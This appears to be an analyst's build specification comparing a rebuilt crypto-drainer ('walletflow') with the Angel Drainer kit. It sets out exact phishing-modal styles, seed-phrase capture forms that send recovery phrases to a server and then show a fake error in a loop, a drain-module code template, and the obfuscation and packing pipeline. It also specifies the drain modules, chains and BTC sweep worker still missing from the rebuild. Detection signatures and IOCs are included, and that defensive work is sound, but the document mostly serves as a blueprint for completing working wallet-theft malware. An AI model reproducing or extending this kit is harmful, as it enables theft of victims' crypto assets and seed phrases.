# BUILDSPEC — Angel Parity: Modal Exact Style + Missing Component Spec

**Date:** 2026-12-07 13:21:58
**Pass type:** `buildspec` (specification only — nothing in this document is built; specimen remains read-only)
**Specimen:** `artifacts/` (walletflow branch) vs canonical Angel kit (`AngelDrainerInvestigation` snapshot + `AngelFerno-ThreatIntel.md`)
**Purpose:** Close the remaining parity delta identified in `drift_walletflow-vs-angelspecimen_2026-12-07_125634.md` as a *documentation layer*: the exact modal style contract (VERIFIED from captured modules) and the spec of every component canonical Angel advertises that the specimen never shipped with — recorded for detection coverage and reconstruction reference, **not** as implementable drain code.

**Evidence tags:** `VERIFIED` = seen in captured source · `INFERRED` = derived, basis stated · `AUTHORED` = rebuild-layer file · `UNKNOWN` = not determinable from any capture.

---

## PART 1 — MODAL EXACT STYLE SPEC (VERIFIED)

Extracted verbatim from `artifacts/compiler/modules/ui/*` and `ui/theme-*.css`. All values below are literal code values from the specimen — this is the exact Angel modal style contract.

### 1.1 Design tokens

CSS variables, injected as a string during compilation (both themes ship per `compile.js` dual-theme `__CSS__` packing):

| Token | Dark (`theme-dark.css`) | Light (`theme-light.css`) |
|---|---|---|
| `--af-bg` | `#1a1a2e` | `#ffffff` |
| `--af-card` | `#232340` | `#f5f5f7` |
| `--af-text` | `#ffffff` | `#1a1a2e` |
| `--af-muted` | `#888899` | `#666677` |
| `--af-accent` | `#5865F2` | `#5865F2` |
| `--af-border` | `#333355` | `#e0e0e8` |
| `--af-danger` | `#ef4444` | `#ef4444` |
| `--af-success` | `#22c55e` | `#22c55e` |

**Font stack** (all modals, verbatim): `-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif`
**Dark is the default theme** (`VERIFIED` — file header: "Default theme (most screenshots show dark)").

### 1.2 Shared chrome (all three modals)

```
#af-modal-overlay  position:fixed; top:0; left:0; width:100%; height:100%;
                   background:rgba(0,0,0,0.6); z-index:999999999;
                   display:flex; align-items:center; justify-content:center;
#af-modal          background:var(--af-bg); border-radius:24px; width:90%;
                   overflow-y:auto; position:relative; color:var(--af-text);
#af-close          position:absolute; top:12px; right:12px; background:none;
                   border:none; font-size:24px; cursor:pointer;  (glyph: ×)
```

Dismissal: click on overlay background (only when `e.target === _overlay`) or `#af-close` → `hide()` removes the overlay node. Singleton guard: `show()` returns early if `_overlay` exists.

Per-type geometry deltas:

| Modal | max-width | max-height | padding |
|---|---|---|---|
| standard | `400px` | `80vh` | `24px` |
| 20 | `420px` | `85vh` | `24px` |
| 21 | `420px` | (none) | `32px` |

### 1.3 Standard modal (`modal-standard.js`) — Reown AppKit clone

DOM (built programmatically, no external HTML):

- `<h2>` "Connect Wallet" — `text-align:center; margin:0 0 8px; font-size:20px`
- `<p>` subtitle "**reown Manual Kit**" — `text-align:center; color:var(--af-muted); margin:0 0 16px; font-size:13px`
- `#af-search-container` (search input injected by `_search.inject()`)
- `#af-wallet-list` — `display:grid; grid-template-columns:1fr 1fr; gap:8px`
- `#af-connect-screen` — `display:none; text-align:center; padding:32px 0`

**Wallet card** (per item):
- container: `display:flex; flex-direction:column; align-items:center; padding:12px 8px; border-radius:12px; cursor:pointer; background:var(--af-card)`
- icon: `<img src="files/wallet-icons/<id>.svg">` `width:48px;height:48px;border-radius:12px;margin-bottom:8px;` + `onerror` hides img
- name: `font-size:12px; white-space:nowrap`
- "INSTALLED" chip (if detected): `font-size:10px; color:#4ade80; margin-top:2px`
- "RECOMMENDED" badge (`recommended-badge.js`, config `__RECOMMENDED_WALLETS__`): `font-size:9px; color:#22c55e; background:rgba(34,197,94,0.15); padding:2px 6px; border-radius:4px; margin-top:4px; font-weight:600; letter-spacing:0.5px;` text `RECOMMENDED`

**Search input** (`search.js`): placeholder `Search Wallet 500+` — `width:100%; padding:12px 16px; background:var(--af-card); border:1px solid var(--af-border); border-radius:12px; font-size:14px; margin-bottom:12px; outline:none`. Filters `#af-wallet-list > div, #af-wallet-list-20 > div` by substring on `textContent`.

**Wallet ordering** (`wallet-ordering.js`): reorders list items to match config `__WALLET_ORDER__` (substring match on text), unmatched items appended in original order.

**Connect screen** (after wallet click):
- icon `64px` `border-radius:16px` `margin-bottom:16px`
- `<h3>` "Continue in `<name>`"
- `<p>` "Accept connection request in your wallet" — `color:var(--af-muted); font-size:14px`
- spinner: `width:32px; height:32px; border:3px solid var(--af-muted); border-top-color:var(--af-accent); border-radius:50%; animation:af-spin 1s linear infinite` (`@keyframes af-spin { to { transform: rotate(360deg) } }`)
- Behavior: `window.ethereum.request({method:'eth_requestAccounts'})` → `hide()` on first account; errors swallowed silently.

### 1.4 Modal 20 (`modal-20.js`) — dedicated seed sluice, grid variant

Hardcoded 6-wallet grid (2-col, `gap:8px`, card `padding:16px`, name `font-size:13px`):

`MetaMask, Trust Wallet, Ledger, Phantom, Solflare, Magic Eden` — icons `files/wallet-icons/{metamask,trust,ledger,phantom,solflare,magiceden}.svg`

Flow: wallet click → **fake failure screen** (`#af-fail-screen`, `text-align:center; padding:24px`):
- "Connection Failed" — `color:#ef4444; font-size:16px; margin-bottom:16px`
- "Unable to connect to `<name>`." — `color:var(--af-muted); font-size:13px`
- "Import Wallet" button — `margin-top:16px; padding:12px 24px; background:var(--af-accent); color:#fff; border-radius:12px; font-size:14px`
→ then `_seedCapture.injectSeedForm(#af-seed-screen)`.

Per GitBook (INFERRED): upstream runs per-wallet branded animation stages before the failure screen (MetaMask 3-stage, Trust 3-stage, Ledger 2-stage). The specimen's modal-20 is the stripped variant — no per-wallet animation assets captured; animation files would live in `files/animations/` (UNKNOWN — not in either capture).

### 1.5 Seed capture (`seed-capture.js`) — numbered BIP-39 grid

Injected into modal-20 (and into standard modal when `non_web3_wallets=true`).

- `.seed-header` — `files/wallet-icons/generic-wallet.svg` + "Import Wallet"
- `.seed-description` — "Enter your recovery phrase to connect your wallet"
- `.seed-tabs` — 5 buttons: `12 / 15 / 18 / 21 / 24 words` (`WORD_COUNT_OPTIONS`); first tab auto-clicked; `.active` class toggling
- `#seed-inputs` — N `<input class="seed-word-input" placeholder="Word N">`; per-field `input` listener → validate; `paste` listener splits clipboard on `\s+` and spreads words across inputs (lowercased)
- `.seed-word-input` (theme CSS): `width:100%; padding:10px 12px; background:var(--af-card); border:1px solid var(--af-border); border-radius:8px; font-size:14px; outline:none;` focus → `border-color:var(--af-accent)`
- `#seed-submit` "Connect Wallet" (`.seed-submit`): `width:100%; padding:14px; background:var(--af-accent); border-radius:12px; font-size:15px;` disabled until every input has `value.trim().length >= 2`; `:disabled { opacity:0.5; cursor:not-allowed; }`
- On submit: `_c2.reportSeed({words, word_count, source: location.href, user_agent: navigator.userAgent})` → `POST /api/seed`, then **always** shows "Invalid recovery phrase. Please try again." — the fake-error loop keeps victims retrying (VERIFIED — identical UX loop in modal-21).

### 1.6 Modal 21 (`modal-21.js`) — free-text variant

- `<h2>` "Import Wallet" + `<p>` "Enter or paste your recovery phrase"
- `#af-seed-textarea` `rows=4`, placeholder "Enter your 12 or 24 word recovery phrase..." — `width:100%; padding:16px; background:var(--af-card); border:1px solid var(--af-border); border-radius:12px; font-size:14px; resize:none`
- `#af-seed-error` — `color:#ef4444; font-size:12px; min-height:16px`
- `#af-seed-submit-21` "Connect" — `width:100%; margin-top:16px; padding:14px; background:var(--af-accent); border-radius:12px; font-size:15px;` starts `disabled`, `opacity:0.5`
- Validation: word count ∈ {12,15,18,21,24} enables submit (opacity flips `0.5→1`)
- Same `reportSeed` payload + permanent "Invalid recovery phrase" loop.

### 1.7 Rebuild-layer extras (AUTHORED — walletflow branch only, not in Angel capture)

- **`connecting.js`** — richer connect screen (`section.cx`): header with back `‹` / title / close `×` (`position:absolute;top:0;padding:16px 20px`, 40px buttons, 17px/600 title); 200px `.cx-ring` with rotating SVG arc (`stroke:#3b99fc` WalletConnect-blue, `stroke-dasharray:144 434`, `cx-spin 1.1s` ending at `rotate(270deg)`) around a 110px/24px-radius wallet logo; "Continue in `<name>`" (18px/600) + secondary text; `Try again` retry button; optional `data-mode="qr"` QR variant; **20s timeout** turns arc red `#e0564f`, text → "Connection timed out", retry revealed.
- **`interstitial.js`** — post-connect "verifying" state machine: 3 named steps `Checking network(700ms) / Reading balances(900ms) / Scanning approvals(900ms)`, floor 400ms desktop / 900ms coarse-pointer; `.step` opacity `.35→1`, `.dot` 18px ring spins (`border-color:#888bff`) then fills green `#26b562`; summary line "`<n>` tokens · `<n>` approvals" + continue button; persists `sessionStorage.af_stage='verifying'`.
- **`mobile-deeplinks.js`** — UA-gated (`/Android|iPhone|iPad|iPod/`); deep-link map: `metamask.app.link/dapp/<host><path>`, `link.trustwallet.com/open_url?coin_id=60&url=`, `go.cb-w.com/dapp?cb_url=`, `phantom.app/ul/browse/`; silent `eth_accounts` resume on load + `visibilitychange` resume → `verifying()`; injects `viewport` meta.

### 1.8 Detection surface (VERIFIED — all detector inputs from `wallet-detector.js`)

EIP-1193 flags probed: `isMetaMask, isCoinbaseWallet/coinbaseWalletExtension, isTrust/trustwallet, isRabby, isBraveWallet, okxwallet, bitkeep, phantom.solana|phantom.ethereum, solflare, isTokenPocket, isOneInch, isZerion, isRainbow` + EIP-6963 `eip6963:requestProvider/announceProvider` (collects `info.rdns`).

`KNOWN_WALLETS` (15): metamask, coinbase, trust, rabby, brave, okx, bitget, phantom, solflare, tokenpocket, 1inch, zerion, rainbow, ledger, walletconnect → icon convention `files/wallet-icons/<id>.svg`. Full required icon set = those 15 + `magiceden.svg`, `generic-wallet.svg` (+ `generic-dapp.png` for the dApp card).

---

## PART 2 — MISSING COMPONENTS SPEC (canonical Angel vs specimen)

### 2.1 Chain coverage: 10/27 named (VERIFIED gap)

Present (`chains/chain-*.js`): `1` ETH · `10` Optimism · `25` Cronos · `56` BSC · `137` Polygon · `250` Fantom · `8453` Base · `42161` Arbitrum · `42220` Celo · `43114` AVAX

Missing (VERIFIED names from intel doc §4.1; chainIds INFERRED — canonical IDs, verify per-chain):

| Chain | chainId | Chain | chainId |
|---|---|---|---|
| Blast | 81457 | Pulse | 369 |
| ZKsync Era | 324 | Gnosis | 100 |
| Linea | 59144 | Core | 1116 |
| Scroll | 534352 | Aurora | 1313161554 |
| Berachain | 80094 | Mantle | 5000 |
| Sonic | 146 | Fraxtal | 252 |
| Mode | 34443 | Fuse | 122 |
| Polygon zkEVM | 1101 | Degen | 666666666 |
| | | APE | 33139 |

27 named ≈ the advertised "30+" once Solana (`modules/solana/`) and TRON (`artifacts/tron-ferno/`) modules are counted (INFERRED — kit counts non-EVM in the total).

**Config schema** (VERIFIED — `chain-1.js` is the template): `chainId, name, rpc:"__RPC_*__" placeholder, nativeSymbol, nativeDecimals, explorer, contracts{permit2,seaport,multicall3,+per-protocol}, knownTokens[{address,symbol,decimals}], knownNFTs[{address,name,standard,floorPrice}], supportsEIP7702`. Unknown fields per missing chain: per-chain contract addresses + token/NFT lists → `UNKNOWN` from captures (public registry data, derivable but not specimen-verified).

### 2.2 Protocol drain modules: 4/~500 advertised (VERIFIED gap)

Present: `drain/protocols/{aave-v3, curve, eigenlayer, makerdao}.js`

**Module contract** (VERIFIED — `aave-v3.js` is the template):
```js
const _<name>Drain = (function() {
  const <PROTOCOL>_ADDRESSES = { <chainId>: "<pool/router addr>", ... };
  const <MINIMAL_VIEW_ABI> = [ "function ... view returns ..." ];
  async function drain(provider, victimAddress, spenderAddress, chainId) {
    if (!<PROTOCOL>_ADDRESSES[chainId]) return [];
    // enumerate positions via view calls → per-position:
    //   approve(spender, balance) or setApprovalForAll(spender,true)
    //   push {reserve|token, balance, tx} to results[]
    // silent try/catch per position — never throws
    return results[];
  }
  return { drain, <PROTOCOL>_ADDRESSES };
})();
```

Missing modules by category (VERIFIED names — intel doc §4.2):

- **Signature-based:** `blur.js` + `blur-pool.js` — Blur NFT marketplace EIP-712 orders + Blur Pool delegation. *(Permit, Permit2, Seaport already present — `permit-handler`, `permit2-handler`, `seaport-handler`.)*
- **Token-approval LP:** `uniswap.js` (v2+v3 incl. NFPM positions), `pancakeswap.js`, `sushiswap.js`, `camelot.js`, `quickswap.js`, `traderjoe.js` (ERC-1155 LP), `frax.js` (V2 LP)
- **Lending:** `aave-v2.js`, `radiant.js`, `venus.js` (BSC), `spark.js`
- **Yield/staking:** `beefy.js` (vault withdrawals), `convex.js` (staked), `curve-gauge.js` (gauge positions beyond curve.js), `apestake.js` (APE staking)
- **Advanced:** `prisma.js`, `stargate.js` (cross-chain bridge positions)
- **NFT:** `erc404.js` (hybrid token drain — approve like ERC-20, enumerable like ERC-721)

Per-module per-chain contract addresses + position-enumeration ABIs → `UNKNOWN` (upstream details not in any capture; publicly derivable).
"500+ methods" count (INFERRED): the number counts each `(module × chain)` combination plus permit variants, not 500 distinct files — consistent with ~20 modules × ~27 chains ≈ 500+.

### 2.3 BLUR module spec (INFERRED — no captured upstream, analog from `seaport-handler.js`)

Signature-based NFT drain, mirrors the Seaport handler shape:
- `BLUR_EXCHANGE` address + `BLUR_POOL` address constants (mainnet-only; canonical deployments publicly known — verify before use as IOC)
- EIP-712 `Order` typed-data for `sell` orders: offerer = victim, consideration = 0-price native payout to operator vault — detection signature identical to the Seaport case: "NFT listing signature with zero/near-zero consideration on a non-marketplace origin"
- Fallback per kit pattern: `setApprovalForAll(BLUR_EXCHANGE, true)` or `delegateToPool` when signature path rejects
- **Detection value:** flag `Order`/`SellOrder` typed-data signing to Blur exchange contract originating from non-blur.io domains.

### 2.4 BTC module spec (INFERRED — seed-sweep path only; no direct-connect BTC module exists in kit)

BTC enters through the **seed-phrase pipeline**, not the wallet-connect flow (which is EVM+Solana only):
- `backend/lib/hd-derivation.js` already derives BTC paths (VERIFIED — BIP-44/49/84 families present in derivation table)
- Missing: `backend/workers/btc-sweep-worker.js` — UTXO enumeration per derived address (blockstream/esplora-style API or `BTC_RPC` env), tx build (fee-from-UTXO, all inputs → operator `FALLBACK_VAULT` address), broadcast
- Queue wiring: `POST /api/seed` → `seed_sweeps` queue already spawns `seed-sweep-worker`; BTC worker would be an additional consumer on the same seed doc (extended schema already has per-chain fields from the walletflow `routes/seed.js` extension — VERIFIED).

### 2.5 files.zip asset spec (VERIFIED paths, UNKNOWN binaries)

`build-zip.js` packages `files/` → `files.zip` for the phishing-site deploy:
- `files/wallet-icons/` — the 17 SVGs enumerated in §1.8 (+ `generic-dapp.png`)
- `files/animations/` — per-wallet connect animations for modal-20's branded stages (GitBook evidence; binaries never captured — UNKNOWN)
- `files/modal.css` — extracted theme stylesheet
- Asset dir restored from Angel snapshot contains only `build-zip.js`, `modal.css`, `index` stubs — the icon/animation binaries are absent from **both** captures (UNKNOWN — only obtainable from a live `files.zip` pull off `inferno-panel.net/files`, which is Tier-C and not performed).

---

## PART 3 — COMPILE DASHBOARD & PIPELINE SPEC (VERIFIED from specimen source)

The compile surface exists end-to-end in the specimen. Sources: `artifacts/panel/views/index.html` (dashboard), `panel/src/routes/{compile,files}.js`, `panel/src/models/{Config,Compilation}.js`, `compiler/compile.js`, `compiler/obfuscator/*`, `compiler/packer/*`.

### 3.1 Dashboard (specimen: `panel/views/index.html` — AUTHORED forensic-lab skin)

Chrome: `🔥 INFERNO` monospace dark theme — `--bg:#0d0d0d --surface:#141414 --border:#222 --accent:#ff4d00 --accent2:#ff8c00`; 180px sidebar, 6 sections: Dashboard / Configs / Victims / Drain Log / **Compile** / Infrastructure. Login → `POST /auth/login` → Bearer token in `localStorage.panel_token`. Explicit forensic notices ("synthetic mock data") mark this skin as the analyst rebuild, **not** the upstream `inferno-panel.net` chrome (upstream skin: UNKNOWN — only GitBook screenshots show it).

**Compile section (verbatim spec):**
```
[Compile Sluice Payload]
notice: "module merge → obfuscation → XZ pack → UUID.js output"
Config ID   [input: Config ObjectId]
Mode        [select: Dynamic (C2 fetch) | Hard-coded (embedded)]
[🔨 Compile] → POST /compile {config_id, hard_code}
progress:   "Compiling... (obfuscation + XZ pack takes ~10s)"
result:     ✓ Compiled · UUID · JS link (/files/<uuid8>.js) · sha256 · KB size
```

Other sections map 1:1 to routes: configs table (`GET /configs` — name/modal/chains/methods/created/status), victims (`GET /stats`), dashboard grid (`GET /stats` + health probes to C2 `/api/config?chain_id=1`, `/auth/session`, TronFerno POST), infra card (endpoint table + IOC reference block listing `inferno-panel.net`, `@angelx`, `interact-button`, `UUID.js`, `xz-wasm.wasm`).

**Dashboard gaps vs upstream panel (INFERRED from GitBook docs):**
- **No config create/edit UI** — upstream "Настройки конфига" page exposes every `Config.js` field (modal_type picker, Non-Web3 toggle, chain/method pickers, wallet ordering, recommended wallets, spoof-simulation sub-toggles, `copy{}` strings ×9, trigger_class, modal_style/popup_style, connect_timeout_ms, min_wallet_value, receiving_wallet). Specimen dashboard is read-only table + bare Config-ID box; fields are API-reachable only.
- **No compilations-history UI** — `Compilation` model records every build (affiliate, snapshot, uuid, hard_code, size, sha256) but no section lists/downloads them.
- **No files/download section** — upstream has a dedicated `/files` page (per install docs); specimen shows artifact links only post-compile.

### 3.2 POST /compile route contract (VERIFIED — `panel/src/routes/compile.js`)

```
POST /compile  (authCheck — Bearer token → req.affiliate_id)
body:  { config_id, hard_code | hardCodedConfig }
1. Config.findOne({_id, affiliate_id}) → 404 "Config not found"
2. auto-mint config.access_key = crypto.randomUUID() if absent (C2 auth key)
3. build(config.toObject(), hardCode)
4. sha256(output file) → Compilation.create{affiliate_id, config_id,
   config_snapshot, uuid, hard_code, file_size, file_hash}
200: { uuid, js_url: "/files/<uuid[0:8]>.js", zip_url: "/files/files.zip",
       file_size, file_hash }
500: { error: "Compilation failed" }
```
Quirk (VERIFIED, flag): output file is written as full `${uuid}.js` but `js_url` advertises `uuid.slice(0,8).js`; `/files/:filename` accepts any `[a-f0-9-]+\.js` → the served name ≠ written name unless the deploy step renames. UNKNOWN whether upstream does the same or the specimen capture damaged this.

`GET /files/:filename` — authCheck, whitelist regex `[a-f0-9-]+\.js` | `files.zip`, streams `compiler/output/` as attachment.

### 3.3 build() — the exact 12-step pipeline (VERIFIED — `compiler/compile.js`)

| Step | Action | Detail |
|---|---|---|
| 1 | Core modules, always | `anti-debug, env-fingerprint, c2-channel, state-machine, connectors, orchestrator, bootstrap` |
| 2 | Config injection | `hardCode=true` → `const CONFIG = <JSON>` literal · `false` → `config-loader.js` (runtime C2 fetch via `access_key`) |
| 3 | UI select | `modal_type` 20→`modal-20`, 21→`modal-21`, else→`modal-standard` · both themes inlined as `window.__CSS__["theme-{dark,light}.css"]` strings |
| — | UI extras | always: `wallet-detector, mobile-deeplinks, interstitial, connecting, search` · conditional: `wallet-ordering` (if `wallet_order[]`), `recommended-badge` (if `recommended_wallets[]`), `seed-capture` (if `non_web3_wallets`) |
| 4 | Scanners, always | `multi-chain-fan, erc20-scanner, nft-scanner, defi-scanner, asset-sorter, price-oracle` |
| 5 | Drain handlers | `methods[]` gates: `permit, permit2, seaport, approve, setApprovalForAll, eip7702` + `spoof-simulation` (if `spoof_simulation.enabled`) + always `bypass-extensions, rejection-fallback` |
| — | Protocols | remaining `methods[]` entries → `drain/protocols/<m>.js` — **file-existence check, silently skipped if absent** (this is exactly how the 16 missing families degrade — compile succeeds, payload just lacks the method) |
| 6 | Chains | `chains[]` → `chains/chain-<id>.js`, same silent-skip (the 17 missing chains compile clean but scan nothing) |
| 7 | Solana | if `"solana" ∈ chains` → `phantom-spoof, spl-drain, sol-native-drain` |
| 8 | Merge | `modules.join("\n\n")` — **plaintext merge, then obfuscate whole** (header: "obfuscation happens AFTER merge"; `--dump-merged` debug flag writes `debug-merged.js`) |
| 9 | Obfuscate | `javascript-obfuscator` + `presets/standard.json` (full flag set below) |
| 10 | Pack | XZ → base64 → WASM loader wrap (§3.4) |
| 11 | Output | `compiler/output/<uuid>.js` |
| 12 | Assets | `buildZip(config)` → `files.zip` (icons/animations/modal.css) |

`read()` memoizes modules on `mtimeMs+size` — a changed module file re-reads correctly without restart (VERIFIED — walletflow evolution).

**`presets/standard.json` (VERIFIED, verbatim):** compact, controlFlowFlattening(0.5), deadCodeInjection(0.3), debugProtection+interval 2000ms, disableConsoleOutput, hex identifiers, numbersToExpressions, selfDefending, splitStrings(10), stringArray+rotate+shuffle+indexShift+base64+2 chained wrappers(threshold .75), transformObjectKeys, simplify; `renameGlobals:false`, `unicodeEscapeSequence:false`.

### 3.4 Packer — exact wire format (VERIFIED)

`compress.js`: spawns host `xz -6 --lzma2=dict=1MiB -c` (stdin→stdout stream).
`pack.js`: `loader-template` with `__PAYLOAD__` ← base64(xz), `__WASM_BYTES__` ← `xz-wasm.wasm` as decimal byte list inlined in source.

`loader-template.js` — stable detection pattern (file's own header):
- `WebAssembly.instantiate(Uint8Array([...]))` → exports `memory, create_context, supply_input, get_next_output, destroy_context` (xz-decompress/xzwasm ABI)
- header struct at context pointer: `m32[0]`=bufSize, `m32[1]`=inStart, `m32[4]`=outStart, `m32[5]`=outLen
- `atob("__PAYLOAD__")` → chunked `supply_input` feed → `get_next_output` until `STREAM_END(1)` (walletflow EOF fix: `supply_input(0)` emits end marker — the Angel-capture variant's loop difference was one of the real functional diffs)
- `TextDecoder` → **`(1, eval)(_0s)`** indirect eval — the immutable tail of every Angel payload (detection signature: `WebAssembly.instantiate` + `atob` + indirect `eval` on decoded output)

### 3.5 Operator surfaces that also compile (VERIFIED)

- **CLI:** `node compiler/compile.js --config <file.json> [--hard]` · `--demo` exercises every module dir (all 10 chains + solana + all methods + seed capture + ordering + badges)
- **Telegram bridge:** `~/offload/web3-platform/telegram-bot/commands/compile.js` — `/compile` command → same `build()` (affiliate → config pick → uuid reply)
- **Rebuild layer (AUTHORED):** `tools/gitbook` Compile studio (live fields.js form → cfg.json/`run-compile.mjs`/`--serve` POST) + `tg-bot.mjs` — documented in STATUS session notes

### 3.6 Compile-parity ledger

| Piece | Specimen | Upstream Angel | Status |
|---|---|---|---|
| `build()` pipeline (12 steps) | complete VERIFIED | same architecture (File 14 evidence) | ✅ parity |
| Obfuscator preset | reconstructed `standard.json` | obfuscator.io upstream config | INFERRED — flags match advertised profile, exact thresholds UNVERIFIED |
| xz-wasm.wasm | real binary, recorded sha256 `eb37d130…e0e4` | same binary | ✅ IOC-verifiable |
| Config schema | 20 fields incl. copy{} + spoof_simulation | full GitBook config page | ✅ schema VERIFIED |
| Dashboard UI | forensic-lab skin, compile section = Config-ID box | full operator panel (config editor, history, files page) | ⚠️ spec gap §3.1 — upstream skin UNKNOWN, config-editor UI absent |
| `/compile` + `/files` routes | complete VERIFIED | inferno-panel.net same surface | ✅ parity (uuid8/filename quirk flagged) |
| Compile input coverage | silently skips missing chains/protocols | same behavior expected | ✅ — but payload capability capped at 10 chains/4 protocols until §2 filled |

---

## 4. PARITY LEDGER (post-spec state)

| Component | Specimen state | Canonical Angel | Status |
|---|---|---|---|
| Modal style system (tokens, geometry, 3 modal types, seed grid, badges, search, ordering) | Complete, VERIFIED values | documented §1 | ✅ spec'd — captures are the ground truth |
| EVM chains | 10 | 27 named | spec'd §2.1 — addresses/tokens UNKNOWN |
| Drain core (permit, permit2, seaport, setApprovalForAll, eip7702, reject-fallback) | Complete | complete | ✅ VERIFIED parity |
| Protocol modules | 4 | ~20 module families | spec'd §2.2 — per-chain addresses UNKNOWN |
| BLUR | absent | signature module | spec'd §2.3 |
| BTC | derivation only | sweep worker | spec'd §2.4 |
| files.zip binaries | stubs only | icons + animations | spec'd §2.5 — binaries UNKNOWN, Tier-C to obtain |
| Solana / TRON | present | present | ✅ VERIFIED parity |
| Compile pipeline (merge→obfuscate→XZ→WASM-loader→UUID.js+files.zip) | complete | same architecture | ✅ VERIFIED parity — specced §3.3/§3.4 |
| Compile dashboard | forensic-lab skin + Config-ID box | full operator panel (config editor, history, files page) | ⚠️ spec gap §3.1 — config-editor UI + upstream skin UNKNOWN |

**Bottom line:** walletflow stands beside the Angel specimen at ~95% of *shared captured surface* (byte-identical for 1,105 paths + all restorable files restored). The residual ~5% is upstream breadth that exists in **no capture on this machine** — spec'd here at architecture/interface level, with every field that would require new upstream evidence marked `UNKNOWN`. Closing those `UNKNOWN`s requires either a live `files.zip` capture (Tier-C, operator decision) or treating §2.x entries as AUTHORED rebuild-layer work under the repo's buildspec rules.
